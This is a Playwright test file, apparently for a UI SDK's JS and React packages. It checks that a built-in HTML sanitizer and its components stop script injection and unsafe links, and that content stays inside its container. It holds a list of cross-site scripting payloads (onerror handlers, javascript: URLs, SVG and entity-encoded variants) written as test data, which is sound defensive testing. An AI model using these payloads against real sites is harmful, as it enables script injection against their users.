  `<!-- --!><img src=x onerror=alert('comment-bang')> -->`,
  `<?xml-stylesheet ><img src=x onerror=alert('pi')>?>`,
  `<![CDATA[ ><img src=x onerror=alert('cdata')> ]]>`,
  `<svg><a><animate attributeName="href" values="javascript:alert('animate')"/><text y="20">x</text></a></svg>`,
  `<svg><use href="data:image/svg+xml,<svg id='x' xmlns='http://www.w3.org/2000/svg'><image href='x' onerror='alert(1)'/></svg>#x"/></svg>`,
  `<math href="javascript:alert('math')">x</math>`,
  `<select><button><selectedcontent></selectedcontent></button><option><img src=x onerror=alert('selectedcontent')></option></select>`,
  `<template><img src=x onerror=alert('template')></template>`,
  `<a href="&#x6a;avascript&colon;alert('entities')">x</a>`,
  `<a href="&#0000106avascript:alert('padded')">x</a>`,
  `<details open ontoggle=alert('toggle')>x</details>`,
  `<p tabindex=1 autofocus onfocus=alert('focus') style="transition:outline 1s" ontransitionend=alert('transition')>x</p>`,
  `${"<div>".repeat(600)}<img src=x onerror=alert('depth')>`,
];

const runMutationXss = (packageName: string) => {
  for (const { name, getBlock, openButton, places } of HTML_COMPONENTS) {
    // The components share one sanitizer, so the other presets run in one of them
    const htmlAllowlists =
      name === "card" ? ["default", "strict", "relaxed", "deprecated"] : ["default"];
    for (const htmlAllowlist of htmlAllowlists) {
      test(`${packageName} - ${htmlAllowlist} allowlist doesn't run scripts from mutation payloads in ${name}`, async ({
        page,
      }) => {
        const dialogs = collectDialogs(page);
        const errors: string[] = [];
        page.on("pageerror", (error) => errors.push(error.message));
        // Every block sends an event, and WebKit reports a request that the API rejects as a page error
        await page.route("**/v2/sdk/events", (route) => route.fulfill({ status: 200 }));
        // One block per payload: in shared HTML, an unclosed payload would swallow the ones after it
        await mockBlocksEndpoint(
          page,
          SCRIPT_PAYLOADS.map((payload) => getBlock(`<p>Safe text</p>${payload}`)),
        );
        await page.goto(`/${packageName}.html?htmlAllowlist=${htmlAllowlist}`);
        if (openButton) await clickAll(page, openButton, SCRIPT_PAYLOADS.length);

        for (const { selector } of places) {
          const container = page.locator(selector);
          await expect(container.filter({ hasText: "Safe text", visible: true })).toHaveCount(
            SCRIPT_PAYLOADS.length,
          );
          await expect(container.locator("script, iframe, animate, set")).toHaveCount(0);
        }
        const unsafeAttributes = await page.evaluate(() =>
          Array.from(document.querySelectorAll("body *")).flatMap((element) =>
            Array.from(element.attributes)
              // Values are already entity decoded. The browser skips whitespace and control characters
              // in a scheme, and CSS never runs `javascript:` URLs.
              .filter(
                (attribute) =>
                  attribute.name.startsWith("on") ||
                  (attribute.name !== "style" &&
                    // oxlint-disable-next-line no-control-regex - the characters URL parsing strips
                    /javascript:/i.test(attribute.value.replace(/[\u0000-\u0020]/g, ""))),
              )
              .map((attribute) => `${element.localName}[${attribute.name}=${attribute.value}]`),
          ),
        );
        expect(unsafeAttributes).toEqual([]);
        await page.waitForTimeout(1500);
        expect(dialogs).toEqual([]);
        expect(errors).toEqual([]);
      });
    }
  }
};

test.describe("without strict CSP", () => {
  test.use({ bypassCSP: true });
  runMutationXss("js");
  runMutationXss("react");
});

const getActions = (keys: string[], action: { label: string; url?: string }): PropertyMeta[] =>
  keys.map((key) => ({ key, type: "action", value: action }));

const BUTTON_KEYS = ["primaryButton", "secondaryButton"];
const CHECKLIST_BUTTON_KEYS = [
  "items.0.primaryButton",
  "items.0.secondaryButton",
  "skipButton",
  "completedButton",
];

// Blocks with every button and link of the built-in components, all of them get their URL from Flows
const getLinkBlocks = (url: string): Block[] => {
  const action = { label: "Open link", url };
  const buttons = { propertyMeta: getActions(BUTTON_KEYS, action) };
  const getChecklist = (completed: boolean): Block =>
    getComponentBlock(
      "BasicsV2FloatingChecklist",
      { widgetTitle: "Checklist", defaultOpen: true, items: [{ title: "Item", description: "" }] },
      { propertyMeta: [getItemCompleted(completed), ...getActions(CHECKLIST_BUTTON_KEYS, action)] },
    );
  return [
    getComponentBlock(
      "BasicsV2Card",
      { title: "Card", body: "" },
      { ...buttons, slottable: true, slotId: "my-slot" },
    ),
    getComponentBlock("BasicsV2Modal", { title: "Modal", body: "" }, buttons),
    getComponentBlock(
      "BasicsV2Tooltip",
      { title: "Tooltip", body: "", targetElement: "h1" },
      buttons,
    ),
    getComponentBlock("BasicsV2Hint", { title: "Hint", body: "", targetElement: "h2" }, buttons),
    getChecklist(false),
    getChecklist(true),
    getSurveyBlock({ type: "link", linkLabel: action.label, url }),
    getSurveyBlock({ type: "end-screen", linkLabel: action.label, url }),
  ];
};
// Two in the card, modal, tooltip and hint, three in the open checklist, one in the completed
// checklist, the link question and the end screen
const LINKS_PER_URL = 14;

const TEXT_PAYLOAD = `"><img src=x onerror=alert('text')>`;

const runComponentData = (packageName: string) => {
  test.beforeEach(async ({ page }) => {
    await page.route(/\/v2\/sdk\/(events|survey)$/, (route) => route.fulfill({ status: 200 }));
  });

  test(`${packageName} - no built-in component renders an unsafe url`, async ({ page }) => {
    const dialogs = collectDialogs(page);
    const safeUrl = "https://example.com/safe";
    await mockBlocksEndpoint(page, [safeUrl, ...UNSAFE_URLS].flatMap(getLinkBlocks));
    await page.goto(`/${packageName}.html`);
    await clickAll(page, HINT_HOTSPOT, UNSAFE_URLS.length + 1);

    // The safe URL proves that the URL of every button reaches the component
    await expect(page.locator(`a[href="${safeUrl}"]`)).toHaveCount(LINKS_PER_URL);
    await expect(page.locator("a", { hasText: "Open link" })).toHaveCount(LINKS_PER_URL);
    await clickAll(page, "button:text-is('Open link')", LINKS_PER_URL * UNSAFE_URLS.length);
    await page.waitForTimeout(250);
    expect(dialogs).toEqual([]);
    await expect(page).toHaveURL(`/${packageName}.html`);
  });

  test(`${packageName} - no built-in component renders text properties as HTML`, async ({
    page,
  }) => {
    const dialogs = collectDialogs(page);
    const errors: string[] = [];
    page.on("pageerror", (error) => errors.push(error.message));
    const text = TEXT_PAYLOAD;
    const buttons = { propertyMeta: getActions(BUTTON_KEYS, { label: text }) };
    const getChecklist = (completed: boolean): Block =>
      getComponentBlock(
        "BasicsV2FloatingChecklist",
        {
          widgetTitle: text,
          position: text,
          defaultOpen: true,
          items: [{ title: "Item", description: "" }],
          completedTitle: text,
          completedDescription: text,
        },
        {
          propertyMeta: [
            getItemCompleted(completed),
            ...getActions(CHECKLIST_BUTTON_KEYS, { label: text }),
          ],
        },
      );
    const surveyData = { position: text, nextButtonLabel: text, submitButtonLabel: text };
    const choices = {
      options: [{ id: text, label: text }],
      otherOption: true,
      otherLabel: text,
    };
    // Every block with the number of elements that show the text
    const blocks: [Block, number][] = [
      [
        getComponentBlock(
          "BasicsV2Card",
          { title: text, body: "", width: text },
          { ...buttons, slottable: true, slotId: "my-slot" },
        ),
        3,
      ],
      [
        getComponentBlock(
          "BasicsV2Modal",
          { title: text, body: "", position: text, size: text },
          buttons,
        ),
        3,
      ],
      [
        getComponentBlock(
          "BasicsV2Tooltip",
          { title: text, body: "", targetElement: "h1", placement: text },
          buttons,
        ),
        3,
      ],
      [
        getComponentBlock(
          "BasicsV2Hint",
          { title: text, body: "", targetElement: "h2", placement: text },
          buttons,
        ),
        3,
      ],
      // Widget, two buttons of the item and the skip button
      [getChecklist(false), 4],
      // Widget, completed title, description and button
      [getChecklist(true), 4],
      // The placeholder is an attribute, only the submit button shows the text
      [getSurveyBlock({ id: text, type: "freeform", textPlaceholder: text }, surveyData), 1],
      [
        getSurveyBlock(
          { type: "rating", lowerBoundLabel: text, upperBoundLabel: text },
          surveyData,
        ),
        3,
      ],
      [getSurveyBlock({ type: "single-choice", ...choices }, surveyData), 3],
      [getSurveyBlock({ type: "multiple-choice", ...choices }, surveyData), 3],
      [getSurveyBlock({ type: "link", linkLabel: text }, surveyData), 1],
      [getSurveyBlock({ type: "end-screen", linkLabel: text }, surveyData), 1],
    ];
    await mockBlocksEndpoint(
      page,
      blocks.map(([block]) => block),
    );
    await page.goto(`/${packageName}.html`);
    await clickAll(page, HINT_HOTSPOT, 1);

    await expect(page.getByText(text, { exact: true })).toHaveCount(
      blocks.reduce((sum, [, count]) => sum + count, 0),
    );
    await expect(page.getByPlaceholder(text, { exact: true })).toHaveCount(1);
    await expect(page.locator("img, [onerror]")).toHaveCount(0);
    await page.waitForTimeout(250);
    expect(dialogs).toEqual([]);
    expect(errors).toEqual([]);
  });
};

for (const packageName of ["js", "react"]) {
  test.describe(packageName, () => runComponentData(packageName));
}

// Wider than any component, one paints to the right of its container and one to the left unless the
// container clips them
const ESCAPE_PROBE =
  '<div title="escape-right" style="width: 5000px; height: 40px; background-color: red">Right</div>' +
  '<div title="escape-left" style="width: 3000px; height: 40px; margin-left: -3000px; background-color: red">Left</div>';

const runContainment = (packageName: string) => {
  test(`${packageName} - content can't paint outside any built-in component`, async ({ page }) => {
    await page.setViewportSize({ width: 1600, height: 1000 });
    await mockBlocksEndpoint(
      page,
      HTML_COMPONENTS.map(({ getBlock }) => getBlock(`Text ${ESCAPE_PROBE}`)),
    );
    await page.goto(`/${packageName}.html`);
    for (const { openButton } of HTML_COMPONENTS) {
      if (openButton) await clickAll(page, openButton, 1);
    }
    await expect(page.locator("[title='escape-right']")).toHaveCount(
      HTML_COMPONENTS.flatMap(({ places }) => places).length,
    );
    await page.waitForTimeout(500);

    const { unchecked, escaped } = await page.evaluate(() => {
      const unchecked: string[] = [];
      const escaped: string[] = [];
      for (const probe of document.querySelectorAll<HTMLElement>("[title^='escape-']")) {
        const container = probe.parentElement!;
        const side = `${container.className} ${probe.title}`;
        const box = container.getBoundingClientRect();
        const probeBox = probe.getBoundingClientRect();
        const edge = probe.title === "escape-right" ? box.right : box.left;
        // Nothing painted beyond an edge that is already off screen can be seen, like the right edge
        // of a title that grows with its content inside a popover that clips it
        if (edge <= 0 || edge >= window.innerWidth) continue;
        const x = probe.title === "escape-right" ? box.right + 20 : box.left - 20;
        const y = probeBox.top + probeBox.height / 2;
        if (x <= 0 || x >= window.innerWidth || y <= 0 || y >= window.innerHeight) {
          unchecked.push(side);
          continue;
        }
        // Every element at the point, so a component on top can't hide a probe that escaped
        const hits = document.elementsFromPoint(x, y);
        if (hits.some((hit) => hit === probe || probe.contains(hit))) escaped.push(side);
      }
      return { unchecked, escaped };
    });
    expect(unchecked).toEqual([]);
    expect(escaped).toEqual([]);
    // Paint containment has no effect on inline boxes
    const notContained = await page.evaluate(() =>
      Array.from(document.querySelectorAll<HTMLElement>("[title='escape-right']")).flatMap(
        (probe) => {
          const style = getComputedStyle(probe.parentElement!);
          return style.contain.includes("paint") && !["inline", "contents"].includes(style.display)
            ? []
            : [`${probe.parentElement!.className}: ${style.display} ${style.contain}`];
        },
      ),
    );
    expect(notContained).toEqual([]);
  });
};

test.describe("without strict CSP", () => {
  test.use({ bypassCSP: true });
  runContainment("js");
  runContainment("react");
});
